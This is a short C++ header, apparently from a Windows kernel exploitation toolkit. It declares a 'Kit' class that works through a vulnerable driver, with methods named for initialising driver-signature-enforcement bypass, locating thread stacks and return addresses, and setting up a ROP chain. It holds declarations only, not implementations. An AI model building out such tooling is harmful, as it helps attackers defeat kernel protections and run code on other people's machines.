#pragma once
#include "global.h"
//leetcoded a bit so its time for oob
class VulnerableDriver; 

class Kit {
public:
	kerneloffsets offsets;
	VulnerableDriver& driver;
	Kit(VulnerableDriver& drv) : driver(drv), offsets{ 0 } {}

	bool InitBase() { //======= initilization 
		return initoffset(driver, offsets, 44); //44 is a magic number, i know bad, it does nothing tho
	}
	bool InitRop() {
		return initoffset(driver, offsets, 1); // 1 for init rop
	}
	bool InitDSE() {
		return initoffset(driver, offsets, 0); //0 for init dse
	}


	 //everything required for a rop chain
	UINT64 tidfinder(DWORD tid);
	UINT64 stackbasefinder(UINT64 ethread);
	UINT64 targetretaddress(UINT64 stackbase, UINT64 ntobase);
	void setuprop();
	void ropreturn(UINT64 ntobase, UINT64 targetret, UINT64 threadhandle);
};
extern Kit* ExploitKit;